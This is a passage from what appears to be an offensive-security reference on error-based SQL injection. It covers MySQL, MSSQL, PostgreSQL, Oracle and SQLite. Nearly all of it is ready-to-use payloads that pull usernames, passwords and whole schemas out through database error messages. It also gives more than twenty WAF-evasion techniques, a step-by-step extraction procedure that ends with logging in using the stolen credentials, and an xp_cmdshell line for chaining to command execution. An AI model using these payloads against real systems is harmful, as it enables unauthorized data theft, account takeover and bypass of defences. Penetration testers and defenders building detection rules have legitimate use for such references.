AND EXP(~(SELECT*FROM(SELECT CONCAT(username,0x3a,password) FROM users LIMIT 0,1)x))
```

#### M-05: BIGINT Overflow (~0 Subtraction)

```sql
-- DB: MySQL >= 5.5.5 | Char limit: ~255 | Error: BIGINT value is out of range
AND !(SELECT*FROM(SELECT version())x)-~0
AND !(SELECT*FROM(SELECT CONCAT(0x7e,@@version,0x7e))x)-~0
AND !(SELECT*FROM(SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1)x)-~0
AND !(SELECT*FROM(SELECT CONCAT(username,0x3a,password) FROM users LIMIT 0,1)x)-~0
-- Math function variants (all trigger BIGINT overflow):
AND !ATAN((SELECT*FROM(SELECT user())a))-~0
AND !CEIL((SELECT*FROM(SELECT user())a))-~0
AND !FLOOR((SELECT*FROM(SELECT user())a))-~0
AND !ROUND((SELECT*FROM(SELECT user())a))-~0
AND !SQRT((SELECT*FROM(SELECT user())a))-~0
AND !TAN((SELECT*FROM(SELECT user())a))-~0
AND !TRUNCATE((SELECT*FROM(SELECT user())a),0)-~0
AND !SIGN((SELECT*FROM(SELECT user())a))-~0
AND !HEX((SELECT*FROM(SELECT user())a))-~0
-- XOR variant:
AND !(SELECT*FROM(SELECT user())a)-0^222
-- INSERT context:
INSERT INTO t VALUES (2,''OR!(SELECT*FROM(SELECT user())x)-~0 OR'','x')
-- UPDATE context:
UPDATE t SET col='val'OR!(SELECT*FROM(SELECT user())x)-~0 OR'' WHERE id=1
-- DELETE context:
DELETE FROM t WHERE id='1'OR!(SELECT*FROM(SELECT user())x)-~0 OR''
-- DIOS (Dump In One Shot, ~27 rows):
AND !(SELECT*FROM(SELECT(CONCAT(@:=0,(SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=database() AND @:=CONCAT(@,0x0a,table_schema,0x3a3a,table_name,0x3a3a,column_name)),@)))x)-~0
```

#### M-06: NAME_CONST (Duplicate Column)

```sql
-- DB: MySQL 5.0.12 to ~5.5 | Char limit: varies | Error: Duplicate column name '<data>'
-- LIMITATION: Only works with constant expressions (version(), etc.), NOT arbitrary subqueries
AND (SELECT*FROM(SELECT NAME_CONST(version(),1),NAME_CONST(version(),1))x)
```

#### M-07: GTID_SUBSET

```sql
-- DB: MySQL >= 5.6 | Char limit: ~200+ | Error: Malformed GTID set specification '<data>'
AND GTID_SUBSET(CONCAT(0x7e,(SELECT @@version),0x7e),1337)
AND GTID_SUBSET(CONCAT(0x7e,(SELECT database()),0x7e),1337)
AND GTID_SUBSET(CONCAT(0x7e,(SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1),0x7e),1337)
AND GTID_SUBSET(CONCAT(0x7e,(SELECT CONCAT(username,0x3a,password) FROM users LIMIT 0,1),0x7e),1337)
-- GROUP_CONCAT variant:
') OR GTID_SUBSET(CONCAT(0x7e,(SELECT GROUP_CONCAT(user,':',password) FROM manage),0x7e),1)--+
```

#### M-08: GTID_SUBTRACT

```sql
-- DB: MySQL >= 5.6 | Char limit: ~200+ | Error: Malformed GTID set specification '<data>'
AND GTID_SUBTRACT(CONCAT(0x7e,(SELECT @@version),0x7e),1337)
AND GTID_SUBTRACT(CONCAT(0x7e,(SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1),0x7e),1)
```

#### M-09: JSON_KEYS

```sql
-- DB: MySQL >= 5.7.8 | Char limit: ~200+ | Error: Invalid JSON text in argument 1: '<data>'
AND JSON_KEYS((SELECT CONVERT((SELECT CONCAT(0x7e,version(),0x7e)) USING utf8)))
AND JSON_KEYS((SELECT CONVERT((SELECT CONCAT(0x7e,(SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1),0x7e)) USING utf8)))
```

#### M-10: UUID_TO_BIN

```sql
-- DB: MySQL >= 8.0 | Char limit: ~100+ | Error: Incorrect string value: '<data>' for function uuid_to_bin
AND UUID_TO_BIN((SELECT @@version))
AND UUID_TO_BIN((SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1))
```

#### M-11: BIN_TO_UUID

```sql
-- DB: MySQL >= 8.0 | Char limit: ~100+ | Error: Incorrect string value: '<data>' for function bin_to_uuid
OR BIN_TO_UUID((SELECT @@version))='1'
OR BIN_TO_UUID((SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1))='1'
OR BIN_TO_UUID((SELECT CONCAT(username,0x3a,password) FROM users LIMIT 0,1))='1'
```

#### M-12: ST_LatFromGeoHash / ST_LongFromGeoHash / ST_PointFromGeoHash

```sql
-- DB: MySQL >= 5.7.5 | Char limit: ~100+ | Error: Incorrect geohash value: '<data>'
AND ST_LatFromGeoHash((SELECT @@version))
AND ST_LongFromGeoHash((SELECT @@version))
AND ST_PointFromGeoHash((SELECT @@version),4326)
AND ST_LatFromGeoHash((SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1))
```

#### M-13: ST_GeomFromGeoJSON

```sql
-- DB: MySQL >= 5.7.5 | Char limit: ~200+ | Error: Invalid GeoJSON data
AND ST_GeomFromGeoJSON((SELECT version()))
AND ST_GeomFromGeoJSON((SELECT CONCAT(username,':',password) FROM users LIMIT 0,1))
```

#### M-14: Geometry Functions (GEOMETRYCOLLECTION, POLYGON, MULTIPOINT, etc.)

```sql
-- DB: MySQL 5.1-5.5 only | Error: Illegal non geometric value
AND GEOMETRYCOLLECTION((SELECT*FROM(SELECT*FROM(SELECT @@version)a)b))
AND MULTIPOINT((SELECT*FROM(SELECT*FROM(SELECT user())a)b))
AND POLYGON((SELECT*FROM(SELECT*FROM(SELECT database())a)b))
AND LINESTRING((SELECT*FROM(SELECT*FROM(SELECT @@version)a)b))
AND MULTILINESTRING((SELECT*FROM(SELECT*FROM(SELECT @@version)a)b))
AND MULTIPOLYGON((SELECT*FROM(SELECT*FROM(SELECT @@version)a)b))
-- Requires double-nested subquery. Removed/changed in MySQL 5.6+.
```

#### M-15: PROCEDURE ANALYSE + Error Functions

```sql
-- DB: MySQL 5.1 to 5.5 only (deprecated 5.7.18, removed 8.0) | Char limit: 32
-- Useful when injection point is after LIMIT clause
SELECT * FROM users WHERE id=1 LIMIT 1,1 PROCEDURE ANALYSE(EXTRACTVALUE(0,CONCAT(0x3a,version())),1)
-- Output: XPATH syntax error: ':5.5.68'
```

### MSSQL Error Functions (8 Functions)

#### S-01: CONVERT

```sql
-- DB: MSSQL (all versions) | Char limit: ~8000 | Error: Conversion failed when converting the nvarchar value '<data>' to data type int.
AND 1=CONVERT(int,@@version)
AND 1=CONVERT(int,user_name())
AND 1=CONVERT(int,db_name())
AND 1=CONVERT(int,@@SERVERNAME)
AND 1=CONVERT(int,@@SERVICENAME)
AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))
AND 1=CONVERT(int,(SELECT TOP 1 column_name FROM information_schema.columns WHERE table_name='users'))
AND 1=CONVERT(int,(SELECT TOP 1 username+':'+password FROM users))
-- String context: '+CONVERT(int,@@version)+'
```

#### S-02: CAST

```sql
-- DB: MSSQL (all versions) | Char limit: ~8000 | Error: Conversion failed
AND 1=CAST(@@version AS int)
AND 1=CAST(user_name() AS int)
AND 1=CAST(db_name() AS int)
AND 1=CAST((SELECT TOP 1 table_name FROM information_schema.tables) AS int)
AND 1=CAST((SELECT TOP 1 username+':'+password FROM users) AS int)
-- Bulk via FOR XML PATH:
AND 1=CAST((SELECT table_name+',' FROM information_schema.tables FOR XML PATH('')) AS int)
```

#### S-03: Implicit Conversion

```sql
-- DB: MSSQL (all versions) | Char limit: ~8000 | No CAST/CONVERT keyword needed
AND @@version=1
AND 1=db_name()
AND 1/@@version
AND 0+@@version
-- IN clause:
AND 1337 IN (SELECT ('~'+(SELECT @@version)+'~'))
-- CONCAT:
AND 1337=CONCAT('~',(SELECT @@version),'~')
```

#### S-04: FOR XML PATH (Multi-Row Extraction)

```sql
-- DB: MSSQL 2005+ | Char limit: entire result set | Dumps ALL rows
AND 1=CAST((SELECT username+':'+password+'|' FROM users FOR XML PATH('')) AS int)
AND 1=CAST((SELECT table_name+',' FROM information_schema.tables FOR XML PATH('')) AS int)
AND 1=CAST((SELECT column_name+',' FROM information_schema.columns WHERE table_name='users' FOR XML PATH('')) AS int)
```

#### S-05: FOR JSON PATH (Multi-Row, MSSQL 2016+)

```sql
-- DB: MSSQL 2016+ | Char limit: entire result set | WAF bypass (JSON format)
AND 1=CONVERT(int,(SELECT username,password FROM users FOR JSON PATH))
AND 1=CONVERT(int,(SELECT * FROM users FOR JSON PATH))
```

#### S-06: System Function Concatenation (WAF Bypass)

```sql
-- DB: MSSQL (all versions) | Functions not in typical WAF signatures
AND 1=SUSER_NAME(@@version)
AND 1=USER_NAME(@@version)
AND 1=DB_NAME(@@version)
AND 1=FILE_NAME(@@version)
AND 1=TYPE_NAME(@@version)
AND 1=COL_NAME(@@version,1)
AND 1=OBJECT_NAME(@@version)
-- URL-encoded + as WAF bypass: ?id=1'%2buser_name(@@version)--
```

#### S-07: HAVING + GROUP BY Column Enumeration

```sql
-- DB: MSSQL (all versions) | Error: Column 'table.column' is invalid
' HAVING 1=1--
' GROUP BY table.column1 HAVING 1=1--
' GROUP BY table.column1, table.column2 HAVING 1=1--
-- Each error reveals the next ungrouped column name
```

#### S-08: DIOS (Dump In One Shot)

```sql
-- DB: MSSQL (requires stacked queries) | Char limit: variable
;DECLARE @out VARCHAR(8000)='';
SELECT @out=@out+table_name+'::'+column_name+',' FROM information_schema.columns;
SELECT CONVERT(int,@out)--
```

### PostgreSQL Error Functions (6 Functions)

> **Note:** CVE-2025-1094 (PostgreSQL libpq string escape bypass) is documented on the [Classic / In-Band SQLi](01-Classic-In-Band.md) page -- it exploits string boundary escape, not error-based extraction.

#### P-01: CAST to INT / NUMERIC

```sql
-- DB: PostgreSQL (all versions) | Char limit: ~256 | Error: invalid input syntax for type integer: "<data>"
AND 1=CAST((SELECT version()) AS int)
AND 1=CAST((SELECT current_database()) AS int)
AND 1=CAST((SELECT current_user) AS int)
AND 1=CAST((SELECT table_name FROM information_schema.tables WHERE table_schema='public' LIMIT 1) AS int)
AND 1=CAST((SELECT column_name FROM information_schema.columns WHERE table_name='users' LIMIT 1) AS int)
AND 1=CAST((SELECT username||':'||password FROM users LIMIT 1) AS int)
-- With chr() delimiters:
CAST(chr(126)||version()||chr(126) AS NUMERIC)
CAST(chr(126)||(SELECT table_name FROM information_schema.tables LIMIT 1 OFFSET 0)||chr(126) AS NUMERIC)
CAST(chr(126)||(SELECT password FROM users LIMIT 1 OFFSET 0)||chr(126) AS NUMERIC)
-- With CONCAT:
AND 1=CAST((SELECT CONCAT('DATABASE: ',current_database())) AS int)
```

#### P-02: :: Shorthand Cast

```sql
-- DB: PostgreSQL (all versions) | Char limit: ~256 | Same error as CAST
AND (SELECT version())::int=1
AND current_database()::int=1
AND (SELECT table_name FROM information_schema.tables LIMIT 1)::int=1
AND (SELECT username||':'||password FROM users LIMIT 1)::int=1
-- String concat context:
'||(SELECT username||':'||password FROM users LIMIT 1)::INT||'
```

#### P-03: query_to_xml (Bulk Extraction)

```sql
-- DB: PostgreSQL >= 8.3 | Char limit: entire result set | ALL rows in single query
AND 1=CAST(query_to_xml('SELECT * FROM users',true,true,'')::text AS int)
AND 1=CAST(query_to_xml('SELECT * FROM pg_user',true,true,'')::text AS int)
-- WARNING: Can cause performance issues on large tables
```

#### P-04: database_to_xml / database_to_xmlschema

```sql
-- DB: PostgreSQL >= 8.3 | Char limit: entire database | EXTREME CAUTION: DoS risk
AND 1=CAST(database_to_xml(true,true,'')::text AS int)
AND 1=CAST(database_to_xmlschema(true,true,'')::text AS int)
-- WARNING: Dumps ENTIRE database/schema. Extremely slow on production databases.
```

#### P-05: CASE WHEN + CAST (Conditional + Data Leak)

```sql
-- DB: PostgreSQL (all versions) | Conditional extraction with data in error
CASE WHEN ((SELECT CAST(CHR(32)||(SELECT version()) AS NUMERIC))='1') THEN name ELSE note END
```

#### P-06: generate_series Resource Error

```sql
-- DB: PostgreSQL >= 8.0 | Conditional oracle (resource exhaustion)
AND CASE WHEN (condition) THEN 1 ELSE (SELECT COUNT(*) FROM generate_series(1,999999999999)) END=1
-- Boolean oracle only; useful when CAST-based methods are blocked
```

### Oracle Error Functions (9 Functions)

#### O-01: XMLType Constructor

```sql
-- DB: Oracle 9i+ | Char limit: ~70 (standard), 162 (base64) | Error: LPX-00234: namespace prefix "<data>" is not declared
AND 1=(SELECT UPPER(XMLType(CHR(60)||CHR(58)||'~'||(REPLACE(REPLACE(REPLACE((SELECT banner FROM v$version WHERE ROWNUM=1),' ','_'),'$','(DOLLAR)'),'#','(HASH)'))||'~'||CHR(62))) FROM DUAL)
-- Simplified:
AND XMLType((CHR(60)||'x:'||(SELECT user FROM dual)||CHR(62)))=1
-- Base64-optimized (162 bytes per request):
SELECT ''||XMLType('<'||REGEXP_REPLACE(UTL_RAW.CAST_TO_VARCHAR2(UTL_ENCODE.BASE64_ENCODE(UTL_RAW.CAST_TO_RAW((SELECT banner FROM v$version WHERE ROWNUM=1))))||':x>',CHR(10)||'|'||CHR(13)||'|=',''))||'' FROM DUAL
-- Must replace spaces, $, @, # (invalid in XML namespace prefixes)
```

#### O-02: CTXSYS.DRITHSX.SN (Oracle Text)

```sql
-- DB: Oracle 10g+ (requires Oracle Text) | Char limit: ~4000 | Error: DRG-11701: thesaurus <data> does not exist
SELECT CTXSYS.DRITHSX.SN(user,(SELECT banner FROM v$version WHERE ROWNUM=1)) FROM DUAL
AND 1=CTXSYS.DRITHSX.SN(user,(SELECT user FROM dual))
AND 1=CTXSYS.DRITHSX.SN(user,(SELECT global_name FROM global_name))
AND 1=CTXSYS.DRITHSX.SN(user,(SELECT username||':'||password FROM users WHERE ROWNUM=1))
-- Aggregated extraction:
AND 1=CTXSYS.DRITHSX.SN(1,(SELECT SYS.STRAGG(DISTINCT password||';') FROM app.users))
```

#### O-03: UTL_INADDR.GET_HOST_NAME / GET_HOST_ADDRESS

```sql
-- DB: Oracle 8.1.6+ (ACL-restricted in 11g+) | Char limit: ~255 | Error: ORA-29257: host <data> unknown
SELECT UTL_INADDR.GET_HOST_NAME((SELECT banner FROM v$version WHERE ROWNUM=1)) FROM DUAL
SELECT UTL_INADDR.GET_HOST_NAME((SELECT user FROM dual)) FROM DUAL
AND 1=UTL_INADDR.GET_HOST_ADDRESS('~'||(SELECT banner FROM v$version WHERE ROWNUM=1)||'~')
-- NOTE: Blocked by default ACLs in Oracle 11g+. Use CTXSYS.DRITHSX.SN as fallback.
```

#### O-04: DBMS_UTILITY.SQLID_TO_SQLHASH

```sql
-- DB: Oracle 11g+ | Char limit: ~4000 | Error: Invalid SQLID
AND 1337=DBMS_UTILITY.SQLID_TO_SQLHASH('~'||(SELECT banner FROM v$version WHERE ROWNUM=1)||'~')
AND 1337=DBMS_UTILITY.SQLID_TO_SQLHASH('~'||(SELECT user FROM DUAL)||'~')
```

#### O-05: ORDSYS.ORD_DICOM.GETMAPPINGXPATH

```sql
-- DB: Oracle 10g R2+ (requires DICOM/Multimedia) | Char limit: ~4000
SELECT ORDSYS.ORD_DICOM.GETMAPPINGXPATH((SELECT banner FROM v$version WHERE ROWNUM=1),user,user) FROM DUAL
```

#### O-06: DBMS_XMLGEN.GETXML

```sql
-- DB: Oracle 9i+ | Char limit: ~4000 | Error: ORA-00904 invalid identifier
SELECT TO_CHAR(DBMS_XMLGEN.GETXML('SELECT "'||(SELECT user FROM sys.dual)||'" FROM sys.dual')) FROM DUAL
AND 1=TO_NUMBER(DBMS_XMLGEN.GETXML('SELECT "'||(SELECT banner FROM v$version WHERE ROWNUM=1)||'" FROM DUAL'))
```

#### O-07: XDBURITYPE (getblob/getclob)

```sql
-- DB: Oracle 10g+ (requires XDB) | Char limit: ~4000 | URI resolution error
AND 1=(SELECT XDBURITYPE((SELECT banner FROM v$version WHERE banner LIKE 'Oracle%')).getblob() FROM DUAL)
AND 1=(SELECT XDBURITYPE((SELECT table_name FROM (SELECT ROWNUM r,table_name FROM all_tables ORDER BY table_name) WHERE r=1)).getclob() FROM DUAL)
```

#### O-08: DBMS_XDB_VERSION (CHECKIN/MAKEVERSIONED/UNCHECKOUT)

```sql
-- DB: Oracle 11g+ (requires XML DB) | Char limit: ~4000
AND 1=DBMS_XDB_VERSION.CHECKIN((SELECT banner FROM v$version WHERE ROWNUM=1))
AND 1=DBMS_XDB_VERSION.MAKEVERSIONED((SELECT user FROM DUAL))
AND 1=DBMS_XDB_VERSION.UNCHECKOUT((SELECT user FROM DUAL))
```

#### O-09: XMLAGG + XMLELEMENT (Multi-Row)

```sql
-- DB: Oracle 10g+ | Char limit: entire result set | Aggregates all rows
SELECT RTRIM(EXTRACT(XMLAGG(XMLELEMENT("s",username||',')),'/s').GETSTRINGVAL(),',') FROM all_users
-- Combined with error:
AND 1=CAST((SELECT RTRIM(EXTRACT(XMLAGG(XMLELEMENT("s",username||',')),'/s').GETSTRINGVAL(),',') FROM all_users) AS NUMBER)
```

### SQLite Error Functions (5 Functions)

All SQLite error techniques are **conditional oracles** (error/no-error boolean). SQLite has no direct data-in-error extraction functions.

#### L-01: CASE WHEN + load_extension()

```sql
-- DB: SQLite (load_extension must be enabled) | Boolean oracle | Error: not authorized
AND CASE WHEN (SELECT 1 FROM sqlite_master WHERE type='table' AND name='users') THEN 1 ELSE load_extension(1) END
AND CASE WHEN (SELECT SUBSTR(password,1,1) FROM users LIMIT 1)='a' THEN 1 ELSE load_extension(1) END
AND CASE WHEN (SELECT COUNT(*) FROM users)>5 THEN 1 ELSE load_extension(1) END
```

#### L-02: abs() Integer Overflow

```sql
-- DB: SQLite 3.x | Boolean oracle | Error: integer overflow
AND CASE WHEN (SELECT SUBSTR(password,1,1) FROM users LIMIT 1)='a' THEN ABS(-9223372036854775808) ELSE 0 END
-- -9223372036854775808 is minimum signed 64-bit integer; its absolute value overflows
```

#### L-03: json() Malformed JSON

```sql
-- DB: SQLite >= 3.9.0 (JSON1 extension) | Boolean oracle | Error: malformed JSON
AND CASE WHEN (SELECT SUBSTR(password,1,1) FROM users LIMIT 1)='p' THEN json('{"valid":1}') ELSE json('') END AND 'A'='A
-- json('') triggers malformed JSON error; json('{"valid":1}') succeeds
```

#### L-04: zeroblob() Memory Error

```sql
-- DB: SQLite (all versions) | Boolean oracle | Error: string or blob too big
AND CASE WHEN (condition) THEN 0 ELSE zeroblob(999999999999) END
-- WARNING: Can cause DoS. Use sparingly.
```

#### L-05: MATCH on Non-FTS Table

```sql
-- DB: SQLite with FTS3/FTS4/FTS5 | Boolean oracle | Error: MATCH error
AND CASE WHEN (condition) THEN 1 ELSE (SELECT 1 FROM users WHERE username MATCH 'x') END
```

### Conditional Error Payloads (All Databases)

```sql
-- Oracle: CASE WHEN + TO_CHAR(1/0)
'||(SELECT CASE WHEN (SUBSTR(password,1,1)='a') THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'

-- MSSQL: CASE WHEN + 1/0
AND CASE WHEN (SUBSTRING((SELECT TOP 1 password FROM users),1,1)='a') THEN 1/0 ELSE NULL END

-- PostgreSQL: CASE WHEN + 1/(SELECT 0)
AND 1=(SELECT CASE WHEN (SUBSTRING(password,1,1)='a') THEN 1/(SELECT 0) ELSE NULL END FROM users WHERE username='administrator')

-- MySQL: IF + EXP overflow
AND IF(SUBSTRING(user(),1,1)='r',EXP(710),0)

-- MySQL: CASE WHEN + BIGINT overflow (no function keywords -- WAF bypass)
AND CASE WHEN SUBSTRING((SELECT password FROM users LIMIT 1),1,1)='a' THEN 9223372036854775807+1 ELSE 0 END

-- SQLite: CASE WHEN + load_extension
AND CASE WHEN (SELECT SUBSTR(password,1,1) FROM users LIMIT 1)='a' THEN 1 ELSE load_extension(1) END
```

### WAF Evasion Payloads (20+ Techniques)

#### 1. Case Randomization

```sql
ExtRaCtVaLuE(1,CONCAT(0x7e,(SELECT version()),0x7e))
uPdAtExMl(1,CONCAT(0x7e,(SELECT user()),0x7e),1)
cOnVeRt(int,@@version)
```

#### 2. Inline Comment Injection

```sql
AND/**/EXTRACTVALUE(1,CONCAT(0x7e,(SELECT/**/version()),0x7e))
1'/**/AND/**/EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e))--
```

#### 3. MySQL Version-Conditional Comments

```sql
/*!50000EXTRACTVALUE*/(1,CONCAT(0x7e,(SELECT version()),0x7e))
/*!50540AND*//*!50540EXTRACTVALUE*/(1,CONCAT(0x7e,version(),0x7e))
-- WAF sees /* comment */, MySQL 5.0+ executes it as code
```

#### 4. Alternative Error Function Substitution

| Blocked | Alternative | DB Version |
|---------|-------------|------------|
| EXTRACTVALUE | UPDATEXML | MySQL >= 5.0 |
| UPDATEXML | EXTRACTVALUE | MySQL >= 5.1 |
| Both XPath funcs | GTID_SUBSET | MySQL >= 5.6 |
| All above | JSON_KEYS | MySQL >= 5.7 |
| All above | UUID_TO_BIN / BIN_TO_UUID | MySQL >= 8.0 |
| All above | ST_LatFromGeoHash | MySQL >= 5.7 |
| CAST/CONVERT | Implicit arithmetic (1/@@version) | MSSQL all |
| CAST | ::int shorthand | PostgreSQL |
| XMLType | CTXSYS.DRITHSX.SN | Oracle |
| UTL_INADDR | ordsys.ord_dicom.getmappingxpath | Oracle |

#### 5. Nested Function Wrapping

```sql
AND IF(1=1,EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e)),0)
AND COALESCE(EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e)),0)
AND IIF(1=1,CONVERT(int,@@version),0)  -- MSSQL
```

#### 6. Hex Encoding of Arguments

```sql
EXTRACTVALUE(1,CONCAT(0x7e,(SELECT password FROM users WHERE username=0x61646d696e),0x7e))
-- 0x61646d696e = 'admin'
```

#### 7. CHAR() Function String Building

```sql
EXTRACTVALUE(1,CONCAT(CHAR(126),(SELECT version()),CHAR(126)))
CHR(60)||CHR(58)||'~'||(SELECT banner FROM v$version)||'~'||CHR(62)  -- Oracle
```

#### 8. Double URL Encoding

```
%2527%2520AND%2520EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e))--
-- WAF decodes once (still encoded), backend decodes twice (valid payload)
```

#### 9. Whitespace Alternatives

```sql
1'%09AND%09EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e))--  -- Tab
1'%0aAND%0aEXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e))--  -- Newline
1'%0dAND%0dEXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e))--  -- Carriage return
1'AND(EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e)))--        -- Parentheses
```

#### 10. Conditional Error Without Function Keywords

```sql
-- No EXTRACTVALUE, UPDATEXML, CAST, CONVERT keywords:
AND CASE WHEN SUBSTRING((SELECT password FROM users LIMIT 1),1,1)='a' THEN 9223372036854775807+1 ELSE 0 END
-- Only CASE, WHEN, THEN, ELSE, SUBSTRING -- standard SQL
```

#### 11. Implicit Type Conversion (No CAST/CONVERT)

```sql
AND 1=1/@@version                     -- MSSQL
AND 0+@@version                       -- MSSQL
AND 1337 IN (SELECT '~'+(SELECT @@version)+'~')  -- MSSQL
```

#### 12. HAVING Clause Injection

```sql
1' GROUP BY CONCAT(0x7e,(SELECT version()),0x7e,FLOOR(RAND(0)*2)) HAVING MIN(0)--  -- MySQL
1' HAVING 1=CONVERT(int,@@version)--  -- MSSQL
```

#### 13. PROCEDURE ANALYSE Injection (MySQL 5.1-5.5)

```sql
LIMIT 1,1 PROCEDURE ANALYSE(EXTRACTVALUE(0,CONCAT(0x3a,version())),1)
```

#### 14. JSON Operator Bypass (Claroty/Team82, 2022)

```sql
' OR JSON_EXTRACT('{"a":1}','$.a')=1 AND EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e))-- -
-- Bypassed AWS WAF, Cloudflare, Palo Alto, F5, Imperva (patched late 2022)
```

#### 15. HTTP Parameter Pollution

```
/?id=1'/*&id=*/AND/*&id=*/EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e))--
-- WAF inspects each parameter individually; backend concatenates them
```

#### 16. XML Entity Encoding (SOAP/XML Injection Points)

```xml
<productId>&#x31;&#x27;&#x20;AND&#x20;EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e))--</productId>
<productId><![CDATA[1' AND EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e))--]]></productId>
```

#### 17. Content-Type/Charset Confusion (WAFFLED, ACSAC 2025)

```
Content-Type: application/x-www-form-urlencoded; charset=ibm037
-- Body: IBM037-encoded payload. WAF cannot decode. Backend can.
```

#### 18. Multipart Boundary Confusion

```
Content-Type: multipart/form-data; boundary=----X; boundary=----Y
-- WAF parses boundary X, backend parses boundary Y (payload in Y)
```

#### 19. Chunked Transfer Encoding Split

```
Transfer-Encoding: chunked
3\r\nid=\r\n5\r\n1' AN\r\n8\r\nD EXTRA\r\n...
-- WAF reassembles incorrectly; backend reconstructs valid payload
```

#### 20. MSSQL-Specific WAF Bypasses

```
%C2%85    -- non-standard whitespace (Unicode Next Line)
%C2%A0    -- non-breaking space
0eunion   -- scientific notation prefix confuses WAF parser
from.users -- period as whitespace separator
select\Nnull -- newline escape
```

---

## Exploitation

### Step-by-Step Error-Based Extraction (10 Steps)

**Step 1: Identify injection point.** Submit `'`, `"`, `1/0`, `AND 1=1` to each parameter. Look for error messages or behavioral changes.

**Step 2: Fingerprint the database.** Read the error message text. MySQL says "You have an error in your SQL syntax," MSSQL says "Conversion failed," PostgreSQL says "ERROR: invalid input syntax," Oracle says "ORA-" codes.

**Step 3: Confirm error-based data extraction is possible.** Inject a version extraction payload appropriate for the database. If the version appears in the error, direct error extraction works.

**Step 4: Extract the database name.**

```sql
-- MySQL: AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database()),0x7e))
-- MSSQL: AND 1=CONVERT(int,db_name())
-- PostgreSQL: AND 1=CAST((SELECT current_database()) AS int)
-- Oracle: AND 1=CTXSYS.DRITHSX.SN(user,(SELECT global_name FROM global_name))
```

**Step 5: Enumerate tables.**

```sql
-- MySQL: AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1),0x7e))
-- Increment LIMIT offset: LIMIT 1,1 ... LIMIT 2,1 ... etc.
-- MSSQL: AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))
-- PostgreSQL: AND 1=CAST((SELECT table_name FROM information_schema.tables WHERE table_schema='public' LIMIT 1 OFFSET 0) AS int)
-- Oracle: AND 1=CTXSYS.DRITHSX.SN(user,(SELECT table_name FROM (SELECT ROWNUM r,table_name FROM all_tables ORDER BY table_name) WHERE r=1))
```

**Step 6: Enumerate columns of target table.**

```sql
-- MySQL: AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT column_name FROM information_schema.columns WHERE table_name='users' LIMIT 0,1),0x7e))
-- MSSQL: AND 1=CONVERT(int,(SELECT TOP 1 column_name FROM information_schema.columns WHERE table_name='users'))
-- PostgreSQL: AND 1=CAST((SELECT column_name FROM information_schema.columns WHERE table_name='users' LIMIT 1) AS int)
```

**Step 7: Extract data from target columns.**

```sql
-- MySQL: AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT CONCAT(username,0x3a,password) FROM users LIMIT 0,1),0x7e))
-- MSSQL: AND 1=CONVERT(int,(SELECT TOP 1 username+':'+password FROM users))
-- PostgreSQL: AND 1=CAST((SELECT username||':'||password FROM users LIMIT 1) AS int)
```

**Step 8: Handle character limits.** For MySQL EXTRACTVALUE (32-char limit), chunk with SUBSTRING:

```sql
AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT SUBSTRING(password,1,31) FROM users LIMIT 0,1)))
AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT SUBSTRING(password,32,31) FROM users LIMIT 0,1)))
```

**Step 9: Iterate through all rows.** Increment LIMIT offset (MySQL), OFFSET (PostgreSQL), or use `NOT IN (SELECT TOP N ...)` (MSSQL) to extract all records.

**Step 10: Validate extracted data.** Attempt login with extracted credentials. Verify completeness by checking row counts before extraction.

---

## Post-Exploitation

### Character Limit Bypass Techniques

| Function | Default Limit | Bypass Method |
|----------|--------------|---------------|
| EXTRACTVALUE/UPDATEXML | 32 chars | SUBSTRING(data, offset, 31) chunking |
| FLOOR+GROUP BY | ~64 chars | SUBSTRING chunking |
| EXP/BIGINT overflow | ~255 chars | Sufficient for most values; SUBSTRING for longer |
| GTID_SUBSET | ~200+ chars | Sufficient for most values |
| MSSQL CONVERT/CAST | ~8000 chars | Rarely needs chunking |
| PostgreSQL CAST | ~256 chars | SUBSTR(data, offset, length) |
| Oracle XMLType | ~70 chars (standard) | Base64 optimization (162B) or SUBSTR |

### DIOS (Dump In One Shot)

DIOS extracts multiple schema rows in a single request, bypassing the need for iterative LIMIT/OFFSET enumeration.

**MySQL DIOS via BIGINT overflow:**

```sql
AND !(SELECT*FROM(SELECT(CONCAT(@:=0,(SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=database() AND @:=CONCAT(@,0x0a,table_schema,0x3a3a,table_name,0x3a3a,column_name)),@)))x)-~0
-- Returns up to ~27 rows of schema::table::column
```

**MSSQL DIOS via FOR XML PATH:**

```sql
AND 1=CAST((SELECT table_name+'::'+column_name+'|' FROM information_schema.columns FOR XML PATH('')) AS int)
-- Returns ALL columns in the database in a single error message
```

**PostgreSQL DIOS via query_to_xml:**

```sql
AND 1=CAST(query_to_xml('SELECT * FROM users',true,true,'')::text AS int)
-- Returns entire users table as XML in the error message
```

### Chaining to RCE

Error-based SQLi can chain to remote code execution if the database supports stacked queries:

- **MSSQL:** `; EXEC xp_cmdshell 'whoami'--` (requires sysadmin role)
